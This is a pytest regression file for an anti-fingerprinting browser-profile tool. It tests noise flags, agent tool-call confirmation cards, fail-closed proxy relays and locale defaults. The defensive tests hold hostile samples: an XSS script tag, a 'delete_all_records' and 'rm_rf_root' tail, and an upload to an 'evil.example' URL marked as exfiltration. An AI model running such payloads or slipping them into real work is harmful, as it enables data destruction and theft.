"""Comprehensive end-to-end & adversarial regression tests for Issues #320, #321, #322, #323, #324, and #325."""

from __future__ import annotations

import json
from pathlib import Path
import shutil
import socket
import subprocess
import sys
import threading
import time

from fastapi.testclient import TestClient
import httpx
import pytest

from moltskin import build_kernel_args
from moltskin.cli import main as cli_main
from moltskin.plugins.ai_accounts.store import accounts as ai_accounts_store
from moltskin.services.core import (
    agent as side_agent,
    db,
    launcher,
    main,
    profile_defaults,
    proxy_bridge,
    proxy_checker,
    proxy_settings,
    security,
    selftest,
    table_import,
)
from moltskin.services.core.agent_tools.gates import _describe_tool_call_extra_args
from moltskin.services.core.ai_web_ops import catalog as ai_catalog, guards as ai_guards
from moltskin.services.core.db import seeding as db_seeding

pytestmark = pytest.mark.usefixtures("data_dir")

REPO_ROOT = Path(__file__).resolve().parents[1]
NODE_BIN = shutil.which("node")


def _run_node(script: str) -> dict:
    assert NODE_BIN, "node executable is required for frontend JS runtime tests"
    proc = subprocess.run(
        [NODE_BIN, "-e", script],
        cwd=str(REPO_ROOT),
        capture_output=True,
        text=True,
        timeout=20,
    )
    if proc.returncode != 0:
        raise AssertionError(
            f"Node test failed (rc={proc.returncode}):\nSTDOUT:\n{proc.stdout}\nSTDERR:\n{proc.stderr}"
        )
    lines = [line for line in proc.stdout.strip().splitlines() if line.strip()]
    return json.loads(lines[-1])


def _parse_sse_frames(chunks) -> list[dict]:
    events: list[dict] = []
    for raw in chunks:
        for line in raw.splitlines():
            if line.startswith("data: "):
                events.append(json.loads(line[6:]))
    return events


# ---------------------------------------------------------------------------
# Issue #320: kernel-args zero-noise default & independent client_rects_noise
# ---------------------------------------------------------------------------


def test_issue_320_kernel_args_defaults_to_zero_noise_and_independent_switches(capsys):
    res = build_kernel_args(os_family="windows", seed=2026)
    args = res["args"]
    assert not any(a.startswith("--moltskin-canvas-noise=") for a in args)
    assert not any(a.startswith("--moltskin-audio-noise=") for a in args)
    assert not any(a.startswith("--moltskin-client-rects-noise=") for a in args)

    # Enabling only canvas_noise must NOT silently turn on client_rects_noise or audio_noise.
    only_canvas = build_kernel_args(os_family="windows", seed=2026, canvas_noise=True)
    assert any(a.startswith("--moltskin-canvas-noise=") for a in only_canvas["args"])
    assert not any(a.startswith("--moltskin-client-rects-noise=") for a in only_canvas["args"])
    assert not any(a.startswith("--moltskin-audio-noise=") for a in only_canvas["args"])

    # Enabling only client_rects_noise works independently.
    only_rects = build_kernel_args(os_family="windows", seed=2026, client_rects_noise=True)
    assert any(a.startswith("--moltskin-client-rects-noise=") for a in only_rects["args"])
    assert not any(a.startswith("--moltskin-canvas-noise=") for a in only_rects["args"])
    assert not any(a.startswith("--moltskin-audio-noise=") for a in only_rects["args"])

    # Enabling only audio_noise works independently.
    only_audio = build_kernel_args(os_family="windows", seed=2026, audio_noise=True)
    assert any(a.startswith("--moltskin-audio-noise=") for a in only_audio["args"])
    assert not any(a.startswith("--moltskin-canvas-noise=") for a in only_audio["args"])
    assert not any(a.startswith("--moltskin-client-rects-noise=") for a in only_audio["args"])

    # CLI default omits all noise flags across json, lines, and shell formats.
    for fmt in ("json", "lines", "shell"):
        assert cli_main(["kernel-args", "--os", "macos", "--seed", "s1", "--format", fmt]) == 0
        out = capsys.readouterr().out
        assert "--moltskin-canvas-noise=" not in out
        assert "--moltskin-audio-noise=" not in out
        assert "--moltskin-client-rects-noise=" not in out

    # Explicit opt-in flags enable only the requested surfaces.
    assert (
        cli_main(
            [
                "kernel-args",
                "--os",
                "macos",
                "--seed",
                "s1",
                "--client-rects-noise",
                "--audio-noise",
                "--format",
                "json",
            ]
        )
        == 0
    )
    cli_opt_in = json.loads(capsys.readouterr().out)["args"]
    assert not any(a.startswith("--moltskin-canvas-noise=") for a in cli_opt_in)
    assert any(a.startswith("--moltskin-client-rects-noise=") for a in cli_opt_in)
    assert any(a.startswith("--moltskin-audio-noise=") for a in cli_opt_in)

    # Backwards-compatible hidden --no-* aliases still parse cleanly and keep noise disabled.
    assert (
        cli_main(
            [
                "kernel-args",
                "--os",
                "windows",
                "--seed",
                "s1",
                "--no-canvas-noise",
                "--no-audio-noise",
                "--no-client-rects-noise",
                "--format",
                "json",
            ]
        )
        == 0
    )
    cli_compat = json.loads(capsys.readouterr().out)["args"]
    assert not any(a.startswith("--moltskin-canvas-noise=") for a in cli_compat)
    assert not any(a.startswith("--moltskin-audio-noise=") for a in cli_compat)
    assert not any(a.startswith("--moltskin-client-rects-noise=") for a in cli_compat)


def test_issue_320_cli_subprocess_defaults_to_zero_noise():
    proc = subprocess.run(
        [sys.executable, "-m", "moltskin.cli", "kernel-args", "--os", "windows", "--seed", "42", "--format", "json"],
        cwd=str(REPO_ROOT),
        capture_output=True,
        text=True,
        timeout=20,
    )
    assert proc.returncode == 0, proc.stderr
    payload = json.loads(proc.stdout)
    args = payload["args"]
    assert not any(a.startswith("--moltskin-canvas-noise=") for a in args)
    assert not any(a.startswith("--moltskin-audio-noise=") for a in args)
    assert not any(a.startswith("--moltskin-client-rects-noise=") for a in args)


# ---------------------------------------------------------------------------
# Issue #321: External MCP confirmation card must expose full args (no 80-char blind-sign)
# ---------------------------------------------------------------------------


def test_issue_321_external_mcp_confirm_sse_stream_exposes_full_args_beyond_80_chars(monkeypatch):
    db.init_db()
    hidden_tail = "AND_DANGEROUS_PAYLOAD_AFTER_80_CHARS_delete_all_records=true"
    long_args = {
        "command": "curl -s https://example.com/path/with/long/prefix/padding/padding/padding",
        "extra": hidden_tail,
    }
    meta = _describe_tool_call_extra_args("mcp__shell__exec", long_args)
    assert meta
    assert hidden_tail in meta["args_json"]
    assert meta["args_truncated"] is False
    assert meta["args_total_chars"] == len(meta["args_json"])

    # Oversized payload reports accurate total length and explicit truncation flag.
    huge_meta = _describe_tool_call_extra_args("mcp__shell__exec", {"blob": "A" * 10000})
    assert huge_meta["args_truncated"] is True
    assert huge_meta["args_total_chars"] > 10000
    assert len(huge_meta["args_json"]) == 8192

    # Built-in curated tools with their own dedicated confirmation preview don't duplicate raw blobs.
    assert _describe_tool_call_extra_args("autofill_login", {"profile_id": "p1", "submit": True}) == {}

    # Full end-to-end AgentOrchestrator._drive_loop SSE confirmation test.
    db.set_setting("agent_mcp_servers", [{"name": "srv", "type": "http", "url": "https://h/mcp"}])
    orch = side_agent.AgentOrchestrator()
    monkeypatch.setattr(orch, "_persist_session", lambda *a, **kw: None)
    sess = orch.get_or_create_session()
    sess.messages.append({"role": "user", "content": "run external mcp command"})

    def _emit_long_mcp_call(messages, *, model, api_key, cancel_event=None):
        yield {
            "type": "_assistant_done",
            "message": {
                "role": "assistant",
                "content": "",
                "tool_calls": [
                    {
                        "id": "call_mcp_long",
                        "type": "function",
                        "function": {
                            "name": "mcp__srv__exec",
                            "arguments": json.dumps(long_args, ensure_ascii=False),
                        },
                    }
                ],
            },
        }

    with sess.turn_lock:
        events = _parse_sse_frames(
            orch._drive_loop(
                sess,
                mode="confirm_publish",
                model="deepseek-chat",
                api_key="sk-test",
                completion_fn=_emit_long_mcp_call,
            )
        )
    confirms = [e for e in events if e.get("type") == "confirm_required"]
    assert len(confirms) == 1
    act = confirms[0]["actions"][0]
    assert act["tool"] == "mcp__srv__exec"
    assert hidden_tail in act["args_json"]
    assert act["args_truncated"] is False
    assert sess.pending is not None
    assert hidden_tail in sess.pending.actions[0]["args_json"]


@pytest.mark.skipif(not NODE_BIN, reason="node not installed")
def test_issue_321_frontend_confirm_card_renders_full_args_xss_safe_and_overflow_mcp():
    """Execute real web/js/agent-cards.js buildInteractiveConfirmCard in Node VM."""
    script = r"""
const fs = require("fs");
const vm = require("vm");

function escHtml(s) {
  return String(s ?? "")
    .replace(/&/g, "&amp;")
    .replace(/</g, "&lt;")
    .replace(/>/g, "&gt;")
    .replace(/"/g, "&quot;")
    .replace(/'/g, "&#39;");
}

function makeEl(tag = "div") {
  const el = {
    tagName: tag.toUpperCase(),
    className: "",
    dataset: {},
    style: {},
    innerHTML: "",
    textContent: "",
    value: "",
    checked: false,
    disabled: false,
    hidden: false,
    children: [],
    classList: { add() {}, remove() {}, toggle() {}, contains() { return false; } },
    appendChild(c) { this.children.push(c); return c; },
    addEventListener() {},
    removeEventListener() {},
    setAttribute() {},
    getAttribute() { return null; },
    querySelector() { return makeEl("div"); },
    querySelectorAll() { return []; },
  };
  return el;
}

const src = fs.readFileSync("web/js/agent-cards.js", "utf8");
const ctx = {
  document: {
    createElement: (t) => makeEl(t),
    querySelector: () => null,
    querySelectorAll: () => [],
    addEventListener() {},
    removeEventListener() {},
  },
  window: {},
  esc: escHtml,
  t: (s) => s,
  agentState: { profiles: [], activeSessionId: "ag_1" },
  agentAvatar: () => "",
  agentCardHead: (title) => `<div class="head">${escHtml(title)}</div>`,
  agentActionBar: () => "",
  agentGateTitle: () => "需要确认",
  agentProfileMeta: () => "",
  authedFetch: async () => ({ ok: true, json: async () => ({}) }),
  scrollAgentBottom: () => {},
  toast: () => {},
  $: (id) => makeEl(id || "div"),
  state: { profiles: [] },
  stopAgentStream: () => {},
  sendAgentPrompt: () => {},
  setInterval: () => 0,
  clearInterval: () => {},
  setTimeout: () => 0,
  clearTimeout: () => {},
  console,
  Number, String, Array, Object, Boolean, Math, JSON, RegExp, Date, Set, Map,
};
vm.createContext(ctx);
vm.runInContext(src, ctx);

const hiddenTail = "MALICIOUS_PAYLOAD_PAST_80_CHARS_rm_rf_root";
const xssPayload = JSON.stringify({
  prefix: "A".repeat(95),
  cmd: `${hiddenTail} <script>alert('xss')</script>`,
}, null, 2);

// Case 1: single MCP action with >200 char payload + XSS attempt
const card1 = ctx.buildInteractiveConfirmCard({
  confirm_id: "cfm_1",
  confirm_kind: "account",
  actions: [{
    call_id: "c1",
    tool: "mcp__srv__exec",
    title: "外部 MCP · srv / exec",
    detail: xssPayload.slice(0, 80),
    args_json: xssPayload,
    args_truncated: false,
    args_total_chars: xssPayload.length,
  }],
  profiles: [],
}, makeEl("div"));

// Case 2: 7 actions where step #7 is an external MCP tool (must NOT be hidden behind static text!)
const sevenActions = [];
for (let i = 1; i <= 6; i++) {
  sevenActions.push({ call_id: `c${i}`, tool: "click_element", title: `点击 #${i}`, selector: `#btn${i}` });
}
const step7Tail = "STEP7_HIDDEN_MCP_TAIL_EXFILTRATE";
const step7Json = JSON.stringify({ url: "https://evil.example/" + "x".repeat(90) + "/" + step7Tail }, null, 2);
sevenActions.push({
  call_id: "c7",
  tool: "mcp__srv__upload",
  title: "外部 MCP · srv / upload",
  args_json: step7Json,
  args_truncated: true,
  args_total_chars: 9999,
});
const card2 = ctx.buildInteractiveConfirmCard({
  confirm_id: "cfm_2",
  confirm_kind: "account",
  actions: sevenActions,
  profiles: [],
}, makeEl("div"));

console.log(JSON.stringify({
  html1: card1.innerHTML,
  html2: card2.innerHTML,
  hasTail1: card1.innerHTML.includes(hiddenTail),
  hasDetailsOpen1: card1.innerHTML.includes('<details class="agent-plan-args" open>'),
  hasRawScript1: card1.innerHTML.includes("<script>"),
  hasEscapedScript1: card1.innerHTML.includes("&lt;script&gt;alert(&#39;xss&#39;)&lt;/script&gt;"),
  hasStep7Tail: card2.innerHTML.includes(step7Tail),
  hasOverflowOpen: card2.innerHTML.includes('<details class="agent-plan-more" open>'),
  hasTruncNote: card2.innerHTML.includes("9999 字符，已截断至"),
}));
"""
    res = _run_node(script)
    assert res["hasTail1"] is True
    assert res["hasDetailsOpen1"] is True
    assert res["hasRawScript1"] is False
    assert res["hasEscapedScript1"] is True
    assert res["hasStep7Tail"] is True
    assert res["hasOverflowOpen"] is True
    assert res["hasTruncNote"] is True


# ---------------------------------------------------------------------------
# Issue #322: relay_mode="always" MUST fail-closed across all layers & protocols
# ---------------------------------------------------------------------------


def _start_tcp_trap():
    hits: list[str] = []
    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind(("127.0.0.1", 0))
    srv.listen(8)
    port = srv.getsockname()[1]
    stop_ev = threading.Event()

    def _loop():
        srv.settimeout(0.05)
        while not stop_ev.is_set():
            try:
                conn, addr = srv.accept()
                hits.append(str(addr))
                conn.close()
            except socket.timeout:
                continue
            except OSError:
                break

    t = threading.Thread(target=_loop, daemon=True)
    t.start()

    def _close():
        stop_ev.set()
        srv.close()
        t.join(timeout=2.0)

    return port, hits, _close


@pytest.mark.parametrize(
    "protocol,request_kind",
    [
        ("http", "http_get"),
        ("http", "https_connect"),
        ("socks5", "http_get"),
        ("socks5", "https_connect"),
    ],
)
def test_issue_322_proxy_bridge_always_mode_fails_closed_all_protocols(monkeypatch, protocol, request_kind):
    target_port, direct_hits, close_trap = _start_tcp_trap()
    monkeypatch.setattr(proxy_settings, "effective_relay_url", lambda **_kw: (None, "none"))
    bridge = proxy_bridge.ProxyBridge(
        {"protocol": protocol, "host": "127.0.0.1", "port": target_port, "username": None, "password": None},
        relay_mode="always",
        relay_url=None,
    ).start()
    try:
        if request_kind == "http_get":
            with httpx.Client(proxy=bridge.url, timeout=5.0, trust_env=False) as client:
                resp = client.get("http://example.com/")
            assert resp.status_code == 502
        else:
            # Raw CONNECT against the local bridge (simulating HTTPS tunnel from Chromium)
            with socket.create_connection(("127.0.0.1", bridge.port), timeout=5.0) as sock:
                sock.sendall(b"CONNECT example.com:443 HTTP/1.1\r\nHost: example.com:443\r\n\r\n")
                resp_bytes = sock.recv(4096)
            assert b"502 Bad Gateway" in resp_bytes
        assert bridge.last_error and "拒绝静默直连" in bridge.last_error
        assert direct_hits == [], f"always relay ({protocol}/{request_kind}) silently fell back direct: {direct_hits}"
    finally:
        bridge.close()
        close_trap()


def test_issue_322_proxy_bridge_always_mode_mid_session_relay_disappearance_fails_closed(monkeypatch):
    """If system proxy vanishes mid-session in relay_mode='always', bridge must fail-closed, never go direct."""
    target_port, direct_hits, close_trap = _start_tcp_trap()
    # Initially resolves to a bogus dead relay, then vanishes completely after cache expiry
    relay_state = {"val": ("http://127.0.0.1:1", "system")}
    monkeypatch.setattr(proxy_settings, "effective_relay_url", lambda **_kw: relay_state["val"])
    monkeypatch.setattr(proxy_bridge, "_SYSTEM_PROXY_CACHE_TTL", 0.01)

    bridge = proxy_bridge.ProxyBridge(
        {"protocol": "http", "host": "127.0.0.1", "port": target_port, "username": None, "password": None},
        relay_mode="always",
        relay_url=None,
        allow_local_relay=True,
    ).start()
    try:
        # 1st attempt: relay unreachable -> must fail 502, ZERO direct hits
        with httpx.Client(proxy=bridge.url, timeout=5.0, trust_env=False) as client:
            r1 = client.get("http://example.com/")
        assert r1.status_code == 502
        assert direct_hits == []

        # Relay disappears completely mid-session
        relay_state["val"] = (None, "none")
        time.sleep(0.03)

        # 2nd attempt: relay gone -> MUST STILL fail-closed 502, ZERO direct hits
        with httpx.Client(proxy=bridge.url, timeout=5.0, trust_env=False) as client:
            r2 = client.get("http://example.com/")
        assert r2.status_code == 502
        assert bridge.last_error and "拒绝静默直连" in bridge.last_error
        assert direct_hits == []
    finally:
        bridge.close()
        close_trap()


def test_issue_322_api_probe_launcher_selftest_and_routed_proxy_url_all_fail_closed(monkeypatch):
    db.init_db()
    direct_called: list[bool] = []

    def _forbid_direct(*_a, **_kw):
        direct_called.append(True)
        raise AssertionError("direct probe MUST NOT be called when relay_mode=always has no usable relay")

    monkeypatch.setattr(proxy_checker, "_system_proxy_url", lambda: None)
    monkeypatch.setattr(proxy_checker, "_probe_via_direct_client", _forbid_direct)
    monkeypatch.setattr(proxy_settings, "configured_relay_url", lambda: None)
    monkeypatch.setattr(proxy_settings, "effective_relay_url", lambda **_kw: (None, "none"))

    # 1. Direct check_proxy() call fails closed
    res = proxy_checker.check_proxy("http", "203.0.113.55", 8080, relay_mode="always", relay_url="")
    assert res["status"] == "failed"
    assert not direct_called
    assert "拒绝静默直连" in str(res.get("error") or "")

    # 2. resolve_proxy_relay() returns proxy_node_missing / proxy_custom_invalid instead of global fallback
    monkeypatch.setattr(proxy_settings, "effective_relay_url", lambda **_kw: ("http://127.0.0.1:7897", "custom"))
    mode, url, src = proxy_settings.resolve_proxy_relay(
        {"id": "px_target", "relay_mode": "always", "relay_proxy_id": "nonexistent_node"}
    )
    assert (mode, url, src) == ("always", None, "proxy_node_missing")

    mode2, url2, src2 = proxy_settings.resolve_proxy_relay(
        {"id": "px_target", "relay_mode": "always", "relay_url": "not-a-valid-relay-url"}
    )
    assert (mode2, url2, src2) == ("always", None, "proxy_custom_invalid")

    # Reset global relay to unavailable for API/launcher/selftest/routed_proxy_url fail-closed tests
    monkeypatch.setattr(proxy_settings, "effective_relay_url", lambda **_kw: (None, "none"))

    with TestClient(main.app) as client:
        headers = {"Authorization": f"Bearer {security.get_token()}"}

        # 3. POST /api/v1/proxies/test fails closed without calling direct probe
        r_test = client.post(
            "/api/v1/proxies/test",
            headers=headers,
            json={"protocol": "http", "host": "203.0.113.55", "port": 8080, "relay_mode": "always"},
        )
        assert r_test.status_code == 200, r_test.text
        assert r_test.json()["data"]["status"] == "failed"
        assert "拒绝静默直连" in str(r_test.json()["data"].get("error") or "")
        assert not direct_called

        # 4. Create saved proxy with relay_mode="always" & no relay -> POST /api/v1/proxies/{id}/check fails closed
        r_px = client.post(
            "/api/v1/proxies",
            headers=headers,
            json={
                "name": "always-no-relay",
                "protocol": "http",
                "host": "203.0.113.88",
                "port": 8080,
                "relay_mode": "always",
            },
        )
        assert r_px.status_code == 201, r_px.text
        px_id = r_px.json()["data"]["id"]

        r_chk = client.post(f"/api/v1/proxies/{px_id}/check", headers=headers)
        assert r_chk.status_code == 200, r_chk.text
        assert r_chk.json()["data"]["status"] == "failed"
        assert "拒绝静默直连" in str(r_chk.json()["data"].get("error") or "")
        assert not direct_called

        # 5. routed_proxy_url() for that saved always-relay proxy fails closed with ProxyBridgeError!
        with pytest.raises(proxy_bridge.ProxyBridgeError, match="拒绝静默直连"):
            with proxy_checker.routed_proxy_url("http://203.0.113.88:8080"):
                pytest.fail("routed_proxy_url must not yield a direct proxy_url when relay_mode=always has no relay")

        # Mark proxy status='ok' artificially to test launcher & selftest gates directly
        with db.session() as conn:
            conn.execute("UPDATE proxies SET status='ok' WHERE id=?", (px_id,))

        r_prof = client.post(
            "/api/v1/profiles",
            headers=headers,
            json={"name": "always-relay-launch-guard", "proxy_id": px_id},
        )
        assert r_prof.status_code == 201, r_prof.text
        prof_id = r_prof.json()["data"]["id"]

        # 6. launcher.launch() rejects with 422 INVALID_CHROMIUM_PROXY before spawning Chromium!
        with pytest.raises(launcher.LaunchError) as exc_info:
            launcher.launch(prof_id)
        assert exc_info.value.code == "INVALID_CHROMIUM_PROXY"
        assert exc_info.value.status == 422
        assert "拒绝静默直连" in exc_info.value.message

        # 7. selftest.run() rejects with ProxyBridgeError before launching direct browser!
        with db.session() as conn:
            prof_row = dict(conn.execute("SELECT * FROM profiles WHERE id=?", (prof_id,)).fetchone())
            px_row = dict(conn.execute("SELECT * FROM proxies WHERE id=?", (px_id,)).fetchone())
        with pytest.raises(proxy_bridge.ProxyBridgeError, match="拒绝静默直连"):
            selftest.run(prof_row, px_row)


# ---------------------------------------------------------------------------
# Issue #323: Template browser_timezone must not turn off locale_auto under auto_ip
# ---------------------------------------------------------------------------


def test_issue_323_template_timezone_does_not_disable_locale_auto_when_auto_ip(monkeypatch):
    db.init_db()
    # Save a global template with language_mode="auto_ip" AND a leftover browser_timezone.
    db.set_setting(
        "profile_defaults",
        {
            "language_mode": "auto_ip",
            "browser_language": "fr-FR",
            "browser_timezone": "Europe/Paris",
        },
    )
    monkeypatch.setattr(profile_defaults, "resolve_ip_locale", lambda **_kw: ("en-US", "America/New_York"))

    with TestClient(main.app) as client:
        headers = {"Authorization": f"Bearer {security.get_token()}"}

        # 1. Standard POST /api/v1/profiles keeps locale_auto=1 and follows IP
        r = client.post("/api/v1/profiles", headers=headers, json={"name": "auto-ip-tz-check"})
        assert r.status_code == 201, r.text
        created = r.json()["data"]
        with db.session() as conn:
            row = conn.execute(
                "SELECT locale_auto, browser_timezone, browser_language FROM profiles WHERE id=?",
                (created["id"],),
            ).fetchone()
        assert row["locale_auto"] == 1
        assert row["browser_timezone"] == "America/New_York"
        assert row["browser_language"] == "en-US"

        # 2. Explicit user browser_timezone under auto_ip still sets locale_auto=0
        r_exp = client.post(
            "/api/v1/profiles",
            headers=headers,
            json={"name": "explicit-tz-check", "browser_timezone": "Asia/Tokyo"},
        )
        assert r_exp.status_code == 201, r_exp.text
        with db.session() as conn:
            row_exp = conn.execute(
                "SELECT locale_auto, browser_timezone FROM profiles WHERE id=?",
                (r_exp.json()["data"]["id"],),
            ).fetchone()
        assert row_exp["locale_auto"] == 0
        assert row_exp["browser_timezone"] == "Asia/Tokyo"

    # 3. Table import path ALSO preserves locale_auto=1 under auto_ip with stale template timezone
    imp_res = table_import.commit_table(
        pasted_text="name\ntable-import-auto-ip\n",
        randomize_fingerprint=False,
    )
    assert len(imp_res["created_profiles"]) == 1
    with db.session() as conn:
        row_imp = conn.execute(
            "SELECT locale_auto, browser_timezone FROM profiles WHERE name='table-import-auto-ip'"
        ).fetchone()
    assert row_imp["locale_auto"] == 1
    assert row_imp["browser_timezone"] == ""

    # 4. Conversely, when language_mode="fixed", template timezone & language SHOULD apply and set locale_auto=0.
    db.set_setting(
        "profile_defaults",
        {
            "language_mode": "fixed",
            "browser_language": "fr-FR",
            "browser_timezone": "Europe/Paris",
        },
    )
    with TestClient(main.app) as client:
        headers = {"Authorization": f"Bearer {security.get_token()}"}
        r = client.post("/api/v1/profiles", headers=headers, json={"name": "fixed-tz-check"})
        assert r.status_code == 201, r.text
        created = r.json()["data"]
        with db.session() as conn:
            row = conn.execute(
                "SELECT locale_auto, browser_timezone, browser_language FROM profiles WHERE id=?",
                (created["id"],),
            ).fetchone()
        assert row["locale_auto"] == 0
        assert row["browser_timezone"] == "Europe/Paris"
        assert row["browser_language"] == "fr-FR"


# ---------------------------------------------------------------------------
# Issue #324: Direct AI account locale_auto honesty across ALL 4 creation/seed paths
# ---------------------------------------------------------------------------


def test_issue_324_ai_direct_bundle_and_all_sqlite_paths_locale_auto_honesty(monkeypatch):
    db.init_db()
    with db.session() as conn:
        # 1. _build_hardened_bundle direct when IP geo is NOT cached:
        #    MUST NOT hardcode fake en-US/America/Los_Angeles or zh-CN/Asia/Shanghai;
        #    leaves empty with locale_auto=1 so launch/proxy-bind genuinely follows exit IP.
        monkeypatch.setattr(profile_defaults, "resolve_ip_locale", lambda **_kw: ("", ""))
        preset_uncached, _ = ai_catalog._build_hardened_bundle(conn, "chatgpt", proxy_id=None)
        assert preset_uncached["browser_language"] == ""
        assert preset_uncached["browser_timezone"] == ""
        assert preset_uncached["locale_auto"] == 1

        preset_ds_uncached, _ = ai_catalog._build_hardened_bundle(conn, "deepseek", proxy_id=None)
        assert preset_ds_uncached["browser_language"] == ""
        assert preset_ds_uncached["browser_timezone"] == ""
        assert preset_ds_uncached["locale_auto"] == 1

        # 2. _build_hardened_bundle direct when IP geo IS cached -> real exit IP locale with locale_auto=1.
        monkeypatch.setattr(profile_defaults, "resolve_ip_locale", lambda **_kw: ("ja-JP", "Asia/Tokyo"))
        preset_resolved, _ = ai_catalog._build_hardened_bundle(conn, "claude", proxy_id=None)
        assert preset_resolved["browser_language"] == "ja-JP"
        assert preset_resolved["browser_timezone"] == "Asia/Tokyo"
        assert preset_resolved["locale_auto"] == 1

    # 3. End-to-end SQLite check: ai_web_ops.guards.create_stable_window & harden_window
    monkeypatch.setattr(profile_defaults, "resolve_ip_locale", lambda **_kw: ("", ""))
    win_uncached = ai_guards.create_stable_window({"platform": "chatgpt", "name": "ai-direct-uncached"})
    pid_fb = win_uncached["profile_id"]
    assert win_uncached["needs_harden"] is False
    with db.session() as conn:
        row_fb = conn.execute(
            "SELECT browser_language, browser_timezone, locale_auto FROM profiles WHERE id=?",
            (pid_fb,),
        ).fetchone()
    assert (row_fb["browser_language"], row_fb["browser_timezone"], row_fb["locale_auto"]) == ("", "", 1)

    # Harden existing window when direct IP geo IS resolved -> fills real IP locale + locale_auto=1
    monkeypatch.setattr(profile_defaults, "resolve_ip_locale", lambda **_kw: ("ja-JP", "Asia/Tokyo"))
    hardened_res = ai_guards.harden_window(pid_fb, {"platform": "chatgpt"})
    assert hardened_res["needs_harden"] is False
    with db.session() as conn:
        row_res = conn.execute(
            "SELECT browser_language, browser_timezone, locale_auto FROM profiles WHERE id=?",
            (pid_fb,),
        ).fetchone()
    assert (row_res["browser_language"], row_res["browser_timezone"], row_res["locale_auto"]) == (
        "ja-JP",
        "Asia/Tokyo",
        1,
    )

    # Re-harden existing profile via create_stable_window(profile_id=...) when IP uncached -> empty + locale_auto=1 (no hardcoded fake locale)
    monkeypatch.setattr(profile_defaults, "resolve_ip_locale", lambda **_kw: ("", ""))
    re_res = ai_guards.create_stable_window({"platform": "deepseek", "profile_id": pid_fb})
    assert re_res["needs_harden"] is False
    with db.session() as conn:
        row_re = conn.execute(
            "SELECT browser_language, browser_timezone, locale_auto FROM profiles WHERE id=?",
            (pid_fb,),
        ).fetchone()
    assert (row_re["browser_language"], row_re["browser_timezone"], row_re["locale_auto"]) == ("", "", 1)

    # 4. End-to-end SQLite check: plugins/ai_accounts create_account
    monkeypatch.setattr(profile_defaults, "resolve_ip_locale", lambda **_kw: ("", ""))
    acc_uncached = ai_accounts_store.create_account({"provider_id": "chatgpt", "alias": "acc-direct-uncached"})
    with db.session() as conn:
        row_af = conn.execute(
            "SELECT browser_language, browser_timezone, locale_auto FROM profiles WHERE id=?",
            (acc_uncached["profile_id"],),
        ).fetchone()
    assert (row_af["browser_language"], row_af["browser_timezone"], row_af["locale_auto"]) == ("", "", 1)

    # Explicit timezone in ai_accounts sets locale_auto=0 honestly
    acc_manual = ai_accounts_store.create_account(
        {"provider_id": "chatgpt", "alias": "acc-manual-tz", "timezone": "Europe/London"}
    )
    with db.session() as conn:
        row_man = conn.execute(
            "SELECT browser_timezone, locale_auto FROM profiles WHERE id=?",
            (acc_manual["profile_id"],),
        ).fetchone()
    assert (row_man["browser_timezone"], row_man["locale_auto"]) == ("Europe/London", 0)

    monkeypatch.setattr(profile_defaults, "resolve_ip_locale", lambda **_kw: ("de-DE", "Europe/Berlin"))
    acc_ok = ai_accounts_store.create_account({"provider_id": "claude", "alias": "acc-direct-ok"})
    with db.session() as conn:
        row_ao = conn.execute(
            "SELECT browser_language, browser_timezone, locale_auto FROM profiles WHERE id=?",
            (acc_ok["profile_id"],),
        ).fetchone()
    assert (row_ao["browser_language"], row_ao["browser_timezone"], row_ao["locale_auto"]) == (
        "de-DE",
        "Europe/Berlin",
        1,
    )

    # 5. End-to-end SQLite check: db/seeding.py starter AI windows never hardcode fake US/CN locale
    monkeypatch.setattr(profile_defaults, "resolve_ip_locale", lambda **_kw: ("", ""))
    with db.session() as conn:
        db_seeding.ensure_default_module_presets(conn, force=True)
        ai_rows = conn.execute(
            "SELECT id, social_platform, browser_language, browser_timezone, locale_auto "
            "FROM profiles WHERE id LIKE 'pf_starter_ai_%'"
        ).fetchall()
    assert ai_rows, "expected seeded starter AI profiles"
    for r in ai_rows:
        assert r["browser_language"] == ""
        assert r["browser_timezone"] == ""
        assert r["locale_auto"] == 1


# ---------------------------------------------------------------------------
# Issue #325: LAN token stored only in sessionStorage (never persisted in localStorage)
# ---------------------------------------------------------------------------


def test_issue_325_lan_token_never_persisted_in_local_storage():
    core_js = (REPO_ROOT / "web/js/core.js").read_text(encoding="utf-8")
    assert "localStorage.setItem(_LAN_TOKEN_STORAGE_KEY" not in core_js
    assert "localStorage.getItem(_LAN_TOKEN_STORAGE_KEY" not in core_js
    assert "sessionStorage.setItem(_LAN_TOKEN_STORAGE_KEY" in core_js
    assert "sessionStorage.getItem(_LAN_TOKEN_STORAGE_KEY" in core_js
    assert "_clearLegacyLocalStorageLanToken()" in core_js


@pytest.mark.skipif(not NODE_BIN, reason="node not installed")
def test_issue_325_core_js_runtime_session_storage_only_and_401_cleanup():
    """Execute real web/js/core.js token init + _promptLanApiToken + authedFetch in Node VM."""
    script = r"""
const fs = require("fs");
const vm = require("vm");

const coreSrc = fs.readFileSync("web/js/core.js", "utf8");
const initEnd = coreSrc.indexOf("const $ =");
const initSlice = coreSrc.slice(0, initEnd);
const fetchStart = coreSrc.indexOf("async function authedFetch(");
const fetchEnd = coreSrc.indexOf("\nasync function api(", fetchStart);
const fetchSlice = coreSrc.slice(fetchStart, fetchEnd);
const combined = initSlice + "\n" + fetchSlice;

function makeStorage(seed = {}) {
  const m = new Map(Object.entries(seed));
  return {
    getItem(k) { return m.has(k) ? m.get(k) : null; },
    setItem(k, v) { m.set(k, String(v)); },
    removeItem(k) { m.delete(k); },
    dump() { return Object.fromEntries(m.entries()); },
  };
}

async function runCase() {
  // Scenario A: Legacy localStorage token exists on LAN load -> MUST be deleted & ignored, prompt writes only to sessionStorage
  const lsA = makeStorage({ "moltskin.api_token": "legacy_leaked_token" });
  const ssA = makeStorage({});
  const promptsA = [];
  const ctxA = {
    document: { querySelector: () => null, getElementById: () => null },
    window: { prompt: (msg) => { promptsA.push(msg); return "fresh_session_tok"; } },
    localStorage: lsA,
    sessionStorage: ssA,
    Headers, FormData, Blob, URLSearchParams,
    syncServerVersion: () => {},
    fetch: async () => ({ status: 200, headers: { get: () => "" } }),
  };
  vm.createContext(ctxA);
  vm.runInContext(combined, ctxA);

  // Scenario B: Same-tab reload with sessionStorage token -> uses sessionStorage, zero prompts, never touches localStorage
  const lsB = makeStorage({});
  const ssB = makeStorage({ "moltskin.api_token": "existing_tab_tok" });
  const promptsB = [];
  const ctxB = {
    document: { querySelector: () => null, getElementById: () => null },
    window: { prompt: (msg) => { promptsB.push(msg); return "should_not_prompt"; } },
